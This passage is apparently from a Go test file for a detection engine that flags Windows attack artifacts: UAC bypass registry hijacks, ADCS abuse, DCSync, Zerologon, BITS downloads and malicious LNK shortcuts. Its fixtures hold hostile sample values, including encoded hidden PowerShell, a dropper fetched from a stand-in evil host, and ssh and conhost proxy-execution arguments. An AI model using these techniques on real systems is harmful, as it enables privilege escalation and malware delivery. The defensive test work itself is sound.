			ID: "lnk-1", CaseID: "c1", Host: "DC01", Timestamp: base.Add(time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "SharpGPOAbuse.lnk",
			Extra:    map[string]string{"target_path": `C:\Tools\SharpGPOAbuse.exe`},
		},
		// Automatic Jump List -> HIGH/MEDIUM
		{
			ID: "jl-1", CaseID: "c1", Host: "DC01", Timestamp: base.Add(2 * time.Minute),
			EventType: model.EventJumpListEntryAccess, ArtifactType: model.ArtifactJumpListAutomatic,
			FilePath: `C:\Temp\GodPotato-NET4.exe`,
			Extra:    map[string]string{"target_path": `C:\Temp\GodPotato-NET4.exe`},
		},
		// Custom Jump List -> HIGH/MEDIUM
		{
			ID: "jl-2", CaseID: "c1", Host: "DC01", Timestamp: base.Add(3 * time.Minute),
			EventType: model.EventJumpListTargetMetadata, ArtifactType: model.ArtifactJumpListCustom,
			FilePath: `C:\Tools\CredentialsFileView.exe`,
		},
		// Prefetch for SeManageVolumeExploit & Advanced_IP_Scanner & Amcache Certipy -> HIGH
		{
			ID: "pf-smv", CaseID: "c1", Host: "DC01", Timestamp: base.Add(4 * time.Minute),
			EventType: model.EventPrefetchExecution, ArtifactType: model.ArtifactPrefetch,
			ProcessName: "SEMANAGEVOLUMEEXPLOIT.EXE-1234ABCD.pf",
		},
		{
			ID: "pf-scan", CaseID: "c1", Host: "DC01", Timestamp: base.Add(5 * time.Minute),
			EventType: model.EventPrefetchExecution, ArtifactType: model.ArtifactPrefetch,
			ProcessName: "ADVANCED_IP_SCANNER_2.5.EXE",
		},
		{
			ID: "am-certipy", CaseID: "c1", Host: "DC01", Timestamp: base.Add(6 * time.Minute),
			EventType: model.EventAmcacheApplication, ArtifactType: model.ArtifactAmcache,
			FilePath: `C:\Tools\certipy.exe`,
		},
		// Benign LNK pointing to a text note mentioning mimikatz -> MUST NOT FIRE
		{
			ID: "lnk-benign-doc", CaseID: "c1", Host: "DC01", Timestamp: base.Add(7 * time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "mimikatz_notes.txt.lnk",
			Extra:    map[string]string{"target_path": `C:\Users\alice\Documents\mimikatz_notes.txt`},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 7 {
		t.Fatalf("got %d findings, want 7: %+v", len(got), got)
	}
	byFirst := map[string]model.Finding{}
	for _, f := range got {
		byFirst[f.SupportingEvents[0]] = f
	}
	if byFirst["ua-1"].Confidence != model.ConfidenceHigh {
		t.Errorf("UserAssist PrintSpoofer confidence = %s, want high", byFirst["ua-1"].Confidence)
	}
	if byFirst["lnk-1"].Confidence != model.ConfidenceMedium {
		t.Errorf("LNK SharpGPOAbuse confidence = %s, want medium", byFirst["lnk-1"].Confidence)
	}
	if byFirst["jl-1"].Confidence != model.ConfidenceMedium {
		t.Errorf("JumpList GodPotato confidence = %s, want medium", byFirst["jl-1"].Confidence)
	}
	if _, fp := byFirst["lnk-benign-doc"]; fp {
		t.Errorf("benign document .lnk triggered offensive-tool-execution")
	}

	// Standalone Jump List or LNK without execution/presence corroboration or cleared EVTX must NOT fire.
	standalone := r.Evaluate([]model.Event{
		{
			ID: "jl-only", CaseID: "c2", Host: "WKSTN-9", Timestamp: base,
			EventType: model.EventJumpListEntryAccess, ArtifactType: model.ArtifactJumpListAutomatic,
			FilePath: `C:\Downloads\mimikatz.exe`,
		},
	})
	if len(standalone) != 0 {
		t.Errorf("standalone Jump List unexpectedly raised finding: %+v", standalone)
	}
}

func TestUACBypassRegistryRule(t *testing.T) {
	base := time.Date(2026, 4, 15, 11, 0, 0, 0, time.UTC)
	r := uacBypassRegistryRule{}

	events := []model.Event{
		// Fodhelper (Default) + DelegateExecute -> grouped into 1 HIGH/HIGH finding
		{
			ID: "uac-1", CaseID: "c1", Host: "WKSTN-01", Timestamp: base,
			EventType: model.EventRegistryPersistence, ArtifactType: model.ArtifactRegistryHive,
			RegistryPath: `HKCU\Software\Classes\ms-settings\Shell\Open\command`,
			FilePath:     `cmd.exe /c powershell.exe -enc AAAA`,
			Extra:        map[string]string{"registry_persistence_type": "uac_bypass", "registry_value_data": `cmd.exe /c powershell.exe -enc AAAA`},
		},
		{
			ID: "uac-2", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(time.Second),
			EventType: model.EventRegistryPersistence, ArtifactType: model.ArtifactWindowsEventLog,
			RegistryPath: `HKU\S-1-5-21-1001\Software\Classes\ms-settings\Shell\Open\command\DelegateExecute`,
			Extra:        map[string]string{"registry_persistence_type": "uac_bypass"},
		},
		// Eventvwr mscfile hijack
		{
			ID: "uac-3", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(time.Minute),
			EventType: model.EventRegistryPersistence, ArtifactType: model.ArtifactRegistryRunKey,
			RegistryPath: `Software\Classes\mscfile\Shell\Open\command`,
			FilePath:     `C:\Users\Public\elevate.exe`,
			Extra:        map[string]string{"registry_persistence_type": "uac_bypass"},
		},
		// wsreset AppX hijack
		{
			ID: "uac-4", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(2 * time.Minute),
			EventType: model.EventRegistryPersistence, ArtifactType: model.ArtifactRegistryHive,
			RegistryPath: `HKCU\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command`,
			FilePath:     `cmd.exe /c start calc.exe`,
			Extra:        map[string]string{"registry_persistence_type": "uac_bypass"},
		},
		// Negative: stock HKLM exefile handler must NOT trigger
		{
			ID: "uac-neg-hklm", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(3 * time.Minute),
			EventType: model.EventRegistryPersistence, ArtifactType: model.ArtifactRegistryHive,
			RegistryPath: `HKLM\SOFTWARE\Classes\exefile\Shell\Open\command`,
			FilePath:     `"%1" %*`,
		},
		// Negative: stock Windows 10/11 UsrClass.dat wsreset DelegateExecute COM CLSID must NOT trigger
		{
			ID: "uac-neg-wsreset-stock", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(4 * time.Minute),
			EventType: model.EventRegistryPersistence, ArtifactType: model.ArtifactRegistryHive,
			RegistryPath: `HKCU\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command\DelegateExecute`,
			FilePath:     `{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}`,
			Extra: map[string]string{
				"registry_persistence_type": "uac_bypass",
				"registry_key":              `HKCU\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command`,
				"registry_value_name":       "DelegateExecute",
				"registry_value_data":       `{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}`,
			},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || !containsStr(f.Techniques, "T1548.002") {
			t.Errorf("unexpected finding: %+v", f)
		}
		if f.SupportingEvents[0] == "uac-1" && len(f.SupportingEvents) != 2 {
			t.Errorf("fodhelper events not grouped: %v", f.SupportingEvents)
		}
	}
}

func TestADCSCertificateAbuseRuleAD(t *testing.T) {
	base := time.Date(2026, 4, 15, 12, 0, 0, 0, time.UTC)
	r := adcsCertificateAbuseRuleAD{}

	events := []model.Event{
		// 1) 4899 template updated -> HIGH/HIGH
		{
			ID: "adcs-4899", CaseID: "c1", Host: "CA01", User: "pkiadmin", Timestamp: base,
			EventType: model.EventCertificateService, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4899,
			Extra: map[string]string{"action": "certificate_template_updated", "template_name": "VulnTemplate"},
		},
		// 2) 5136 modifying pKICertificateTemplate msPKI-Certificate-Name-Flag -> HIGH/HIGH
		{
			ID: "adcs-5136", CaseID: "c1", Host: "DC01", User: "attacker", Timestamp: base.Add(time.Minute),
			EventType: model.EventDirectoryServiceModify, ArtifactType: model.ArtifactWindowsEventLog, EventID: 5136,
			Extra: map[string]string{
				"object_class":   "pKICertificateTemplate",
				"object_dn":      "CN=SubCA,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local",
				"attribute_name": "msPKI-Certificate-Name-Flag",
			},
		},
		// 3) 4887 ESC1 SAN override -> HIGH/HIGH
		{
			ID: "adcs-4887", CaseID: "c1", Host: "CA01", User: `CORP\alice`, Timestamp: base.Add(2 * time.Minute),
			EventType: model.EventCertificateService, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4887,
			Extra: map[string]string{
				"request_id": "77", "template": "VulnTemplate",
				"attributes": "san:upn=administrator@corp.local\nCertificateTemplate:VulnTemplate",
			},
		},
		// 4) IIS ESC8 /certsrv/certfnsh.asp -> HIGH/HIGH (200 OK)
		{
			ID: "adcs-esc8", CaseID: "c1", Host: "CA01", NetworkSource: "10.0.0.99", Timestamp: base.Add(3 * time.Minute),
			EventType: model.EventWebRequest, ArtifactType: model.ArtifactIISLog,
			Extra: map[string]string{"uri_stem": "/certsrv/certfnsh.asp", "status": "200"},
		},
		// Negatives: normal user cert 4887, normal DC auto-enroll 4887, non-ADCS 5136, unrelated IIS request
		{
			ID: "adcs-neg-user", CaseID: "c1", Host: "CA01", User: `CORP\bob`, Timestamp: base.Add(4 * time.Minute),
			EventType: model.EventCertificateService, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4887,
			Extra: map[string]string{"request_id": "78", "template": "User", "subject_name": "CN=bob,CN=Users,DC=corp,DC=local"},
		},
		{
			ID: "adcs-neg-dc", CaseID: "c1", Host: "CA01", User: `CORP\DC01$`, Timestamp: base.Add(5 * time.Minute),
			EventType: model.EventCertificateService, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4887,
			Extra: map[string]string{"request_id": "79", "template": "DomainController", "subject_name": "CN=DC01.corp.local"},
		},
		{
			ID: "adcs-neg-5136", CaseID: "c1", Host: "DC01", User: "admin", Timestamp: base.Add(6 * time.Minute),
			EventType: model.EventDirectoryServiceModify, ArtifactType: model.ArtifactWindowsEventLog, EventID: 5136,
			Extra: map[string]string{"object_class": "user", "object_dn": "CN=bob,CN=Users,DC=corp,DC=local", "attribute_name": "description"},
		},
		{
			ID: "adcs-neg-iis", CaseID: "c1", Host: "WEB01", NetworkSource: "10.0.0.5", Timestamp: base.Add(7 * time.Minute),
			EventType: model.EventWebRequest, ArtifactType: model.ArtifactIISLog,
			Extra: map[string]string{"uri_stem": "/index.html", "status": "200"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || !containsStr(f.Techniques, "T1649") {
			t.Errorf("unexpected ADCS finding: %+v", f)
		}
	}
}

func TestDCSyncReplicationAbuseRule(t *testing.T) {
	base := time.Date(2026, 4, 15, 13, 0, 0, 0, time.UTC)
	r := dcsyncReplicationAbuseRule{}

	t.Run("flags non-machine user and exempts SYSTEM/services/normal DC machine accounts", func(t *testing.T) {
		events := []model.Event{
			{
				ID: "dc-bad", CaseID: "c1", Host: "DC01", User: "attacker", Timestamp: base,
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
			{
				ID: "dc-sys", CaseID: "c1", Host: "DC01", User: "SYSTEM", Timestamp: base.Add(time.Second),
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
			{
				ID: "dc-ns", CaseID: "c1", Host: "DC01", User: `NT AUTHORITY\NETWORK SERVICE`, Timestamp: base.Add(2 * time.Second),
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
			{
				ID: "dc-ls", CaseID: "c1", Host: "DC01", User: "LOCAL SERVICE", Timestamp: base.Add(3 * time.Second),
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
			{
				ID: "dc-peer", CaseID: "c1", Host: "DC01", User: "DC02$", Timestamp: base.Add(4 * time.Second),
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
		}
		got := r.Evaluate(events)
		if len(got) != 1 || got[0].SupportingEvents[0] != "dc-bad" || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("got %+v, want single HIGH/HIGH finding for dc-bad", got)
		}
	})

	t.Run("flags machine account replication when accompanied by 4742 ANONYMOUS LOGON", func(t *testing.T) {
		events := []model.Event{
			{
				ID: "zl-4742", CaseID: "c1", Host: "DC01", User: "ANONYMOUS LOGON", Timestamp: base,
				EventType: model.EventAccountChange, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4742,
				Extra: map[string]string{"action": "computer_modified", "object_name": "DC01$"},
			},
			{
				ID: "zl-4662", CaseID: "c1", Host: "DC01", User: "DC01$", Timestamp: base.Add(5 * time.Second),
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
		}
		got := r.Evaluate(events)
		if len(got) != 1 || got[0].Severity != model.SeverityHigh || got[0].Confidence != model.ConfidenceHigh || len(got[0].SupportingEvents) != 2 {
			t.Fatalf("expected Zerologon-linked DCSync finding with both events, got %+v", got)
		}
	})

	t.Run("exempts routine machine Get-Changes replication and distant 4742 rotations", func(t *testing.T) {
		events := []model.Event{
			{
				ID: "rot-4742", CaseID: "c1", Host: "DC01", User: "ANONYMOUS LOGON", Timestamp: base,
				EventType: model.EventAccountChange, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4742,
				Extra: map[string]string{"action": "computer_modified", "object_name": "DC01$"},
			},
			// Routine Get-Changes (1131f6aa) by DC01$ right after rotation -> must NOT trigger
			{
				ID: "routine-aa", CaseID: "c1", Host: "DC01", User: "DC01$", Timestamp: base.Add(time.Minute),
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
			// Get-Changes-All (1131f6ad) by DC01$ 3 hours later -> outside 10m window, must NOT trigger
			{
				ID: "distant-ad", CaseID: "c1", Host: "DC01", User: "DC01$", Timestamp: base.Add(3 * time.Hour),
				EventType: model.EventDirectoryServiceAccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4662,
				Extra: map[string]string{"properties": "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"},
			},
		}
		if got := r.Evaluate(events); len(got) != 0 {
			t.Fatalf("expected 0 findings on routine DC replication/distant rotation, got %+v", got)
		}
	})
}

func TestZerologonNetlogonAbuseRule(t *testing.T) {
	base := time.Date(2026, 4, 15, 14, 0, 0, 0, time.UTC)
	r := zerologonNetlogonAbuseRule{}

	events := []model.Event{
		// 1) 4742 ANONYMOUS LOGON -> HIGH/HIGH
		{
			ID: "zl-4742", CaseID: "c1", Host: "DC01", User: "ANONYMOUS LOGON", Timestamp: base,
			EventType: model.EventAccountChange, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4742,
			Extra: map[string]string{"action": "computer_modified", "object_name": "DC01$"},
		},
		// 2) 5829 vulnerable secure channel allowed -> HIGH/HIGH
		{
			ID: "nl-5829", CaseID: "c1", Host: "DC01", User: "DC01$", Timestamp: base.Add(time.Second),
			EventType: model.EventServiceMessage, ArtifactType: model.ArtifactWindowsEventLog, EventID: 5829,
			Extra: map[string]string{"category": "netlogon_secure_channel", "machine_account": "DC01$"},
		},
		// 3) Benign 4742 by admin -> ignored
		{
			ID: "benign-4742", CaseID: "c1", Host: "DC01", User: "CORP\\admin", Timestamp: base.Add(2 * time.Second),
			EventType: model.EventAccountChange, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4742,
			Extra: map[string]string{"action": "computer_modified", "object_name": "WKSTN01$"},
		},
	}
	// 4) Burst of 5 Netlogon 5805 failures within 1 minute -> HIGH
	for i := 0; i < 5; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("nl-5805-%d", i), CaseID: "c1", Host: "DC02", User: "DC02$", Timestamp: base.Add(time.Duration(i) * 10 * time.Second),
			EventType: model.EventServiceMessage, ArtifactType: model.ArtifactWindowsEventLog, EventID: 5805,
			Extra: map[string]string{"category": "netlogon_secure_channel", "machine_account": "DC02$"},
		})
	}
	// 5) Only 3 Netlogon 5805 failures on DC03 -> below threshold, ignored
	for i := 0; i < 3; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("nl-low-%d", i), CaseID: "c1", Host: "DC03", User: "DC03$", Timestamp: base.Add(time.Duration(i) * 10 * time.Second),
			EventType: model.EventServiceMessage, ArtifactType: model.ArtifactWindowsEventLog, EventID: 5805,
			Extra: map[string]string{"category": "netlogon_secure_channel", "machine_account": "DC03$"},
		})
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3 (4742 + 5829 + 5805 burst): %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh {
			t.Errorf("severity = %s, want high: %+v", f.Severity, f)
		}
	}

	t.Run("isolated routine 30-day ANONYMOUS 4742 rotation does not alert; remote NTLM 4624 corroborates", func(t *testing.T) {
		routineOnly := []model.Event{
			{
				ID: "rot-1", CaseID: "c2", Host: "DC01", User: "ANONYMOUS LOGON", Timestamp: base,
				EventType: model.EventAccountChange, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4742,
				Extra: map[string]string{"action": "computer_modified", "object_name": "DC01$", "password_last_set": "5/13/2024 8:36:49 PM"},
			},
		}
		if f := r.Evaluate(routineOnly); len(f) != 0 {
			t.Fatalf("isolated routine 4742 unexpectedly triggered: %+v", f)
		}

		corroborated := append(routineOnly, model.Event{
			ID: "ntlm-1", CaseID: "c2", Host: "DC01", User: "DC01$", NetworkSource: "192.0.2.50", Timestamp: base.Add(2 * time.Second),
			EventType: model.EventLogonSuccess, ArtifactType: model.ArtifactWindowsEventLog, EventID: 4624,
			Extra: map[string]string{"auth_package": "NTLM"},
		})
		f := r.Evaluate(corroborated)
		if len(f) != 1 || f[0].Severity != model.SeverityHigh || f[0].Confidence != model.ConfidenceHigh {
			t.Fatalf("corroborated 4742 + remote NTLM 4624 got %+v, want 1 HIGH/HIGH finding", f)
		}
	})
}

func TestBITSSuspiciousDownloadRule(t *testing.T) {
	base := time.Date(2026, 4, 15, 15, 0, 0, 0, time.UTC)
	r := bitsSuspiciousDownloadRule{}

	events := []model.Event{
		// 1) Executable from third-party domain (59 + 60 grouped into 1 HIGH/HIGH)
		{
			ID: "b-1", CaseID: "c1", Host: "WKSTN-01", Timestamp: base,
			EventType: model.EventBITSTransfer, EventID: 59,
			Extra: map[string]string{"bits_event_id": "59", "remote_url": "https://cdn.evil.example/dropper.exe", "local_path": `C:\Users\Public\dropper.exe`},
		},
		{
			ID: "b-2", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(10 * time.Second),
			EventType: model.EventBITSTransfer, EventID: 60,
			Extra: map[string]string{"bits_event_id": "60", "remote_url": "https://cdn.evil.example/dropper.exe", "local_path": `C:\Users\Public\dropper.exe`},
		},
		// 2) Raw IPv4 + non-standard port -> HIGH/HIGH
		{
			ID: "b-3", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(time.Minute),
			EventType: model.EventBITSTransfer, EventID: 59,
			Extra: map[string]string{"bits_event_id": "59", "remote_url": "http://198.51.100.42:8443/stage"},
		},
		// 3) Benign Windows Update / Edge / Chrome / Office / Defender URLs -> ALL EXEMPT
		{
			ID: "b-neg-wu", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(2 * time.Minute),
			EventType: model.EventBITSTransfer, EventID: 59,
			Extra: map[string]string{"remote_url": "http://au.download.windowsupdate.com/c/msdownload/update/software/defu/mpam-fe.exe"},
		},
		{
			ID: "b-neg-ms", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(3 * time.Minute),
			EventType: model.EventBITSTransfer, EventID: 59,
			Extra: map[string]string{"remote_url": "https://officecdn.microsoft.com/pr/update.cab"},
		},
		{
			ID: "b-neg-gvt1", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(4 * time.Minute),
			EventType: model.EventBITSTransfer, EventID: 59,
			Extra: map[string]string{"remote_url": "https://edgedl.me.gvt1.com/edgedl/chrome/install.exe"},
		},
		{
			ID: "b-neg-msedge", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(5 * time.Minute),
			EventType: model.EventBITSTransfer, EventID: 59,
			Extra: map[string]string{"remote_url": "https://msedge.b.tlu.dl.delivery.mp.microsoft.com/edge.cab"},
		},
		{
			ID: "b-neg-onedrive-sfx", CaseID: "c1", Host: "WKSTN-01", Timestamp: base.Add(6 * time.Minute),
			EventType: model.EventBITSTransfer, EventID: 59,
			Extra: map[string]string{"remote_url": "https://oneclient.sfx.ms/Win/Installers/24.201.1006.0005/amd64/OneDriveSetup.exe"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh || !containsStr(f.Techniques, "T1197") {
			t.Errorf("unexpected BITS finding: %+v", f)
		}
	}
}

func TestSuspiciousLNKExecutionRule(t *testing.T) {
	base := time.Date(2026, 4, 15, 16, 0, 0, 0, time.UTC)
	r := suspiciousLNKExecutionRule{}

	events := []model.Event{
		// 1) Double-extension masquerading (.pdf.lnk -> powershell.exe) across created+modified -> 1 HIGH/HIGH finding
		{
			ID: "lnk-pdf-c", CaseID: "c1", Host: "WKSTN-02", Timestamp: base,
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Invoice_2026.pdf.lnk",
			Extra: map[string]string{
				"lnk_path":               "Invoice_2026.pdf.lnk",
				"target_path":            `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
				"command_line_arguments": `-w hidden -ep bypass -enc JABhAD0AMQA=`,
			},
		},
		{
			ID: "lnk-pdf-m", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(time.Second),
			EventType: model.EventLnkTargetModified, ArtifactType: model.ArtifactLNK,
			FilePath: "Invoice_2026.pdf.lnk",
			Extra: map[string]string{
				"lnk_path":               "Invoice_2026.pdf.lnk",
				"target_path":            `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
				"command_line_arguments": `-w hidden -ep bypass -enc JABhAD0AMQA=`,
			},
		},
		// 2) ssh.exe PermitLocalCommand proxy execution -> HIGH/HIGH
		{
			ID: "lnk-ssh", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Sync.lnk",
			Extra: map[string]string{
				"target_path":            `C:\Windows\System32\OpenSSH\ssh.exe`,
				"command_line_arguments": `-o PermitLocalCommand=yes -o LocalCommand="cmd /c calc.exe" localhost`,
			},
		},
		// 3) conhost --headless -> HIGH/HIGH
		{
			ID: "lnk-conhost", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(2 * time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Updater.lnk",
			Extra: map[string]string{
				"target_path":            `C:\Windows\System32\conhost.exe`,
				"command_line_arguments": `--headless cmd.exe /c C:\Users\Public\stage.bat`,
			},
		},
		// 4) cmd.exe /c invoking Temp script -> HIGH/HIGH
		{
			ID: "lnk-cmd", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(3 * time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Report.lnk",
			Extra: map[string]string{
				"target_path":            `C:\Windows\System32\cmd.exe`,
				"command_line_arguments": `/c %TEMP%\loader.vbs`,
			},
		},
		// Negatives: ordinary desktop/start-menu shortcuts + Windows Recent document shortcut
		{
			ID: "lnk-neg-notepad", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(4 * time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Notepad.lnk",
			Extra:    map[string]string{"target_path": `C:\Windows\System32\notepad.exe`},
		},
		{
			ID: "lnk-neg-cmd-bare", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(5 * time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Command Prompt.lnk",
			Extra:    map[string]string{"target_path": `C:\Windows\System32\cmd.exe`},
		},
		{
			ID: "lnk-neg-ps-bare", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(6 * time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Windows PowerShell.lnk",
			Extra:    map[string]string{"target_path": `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`},
		},
		{
			ID: "lnk-neg-recent-pdf", CaseID: "c1", Host: "WKSTN-02", Timestamp: base.Add(7 * time.Minute),
			EventType: model.EventLnkTargetCreated, ArtifactType: model.ArtifactLNK,
			FilePath: "Quarterly_Report.pdf.lnk",
			Extra:    map[string]string{"target_path": `C:\Users\alice\Documents\Quarterly_Report.pdf`},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh || !containsStr(f.Techniques, "T1204.002") {
			t.Errorf("unexpected LNK finding: %+v", f)
		}
		if f.SupportingEvents[0] == "lnk-pdf-c" && len(f.SupportingEvents) != 2 {
			t.Errorf("expected grouped created+modified events for Invoice_2026.pdf.lnk, got %v", f.SupportingEvents)
		}
	}
}
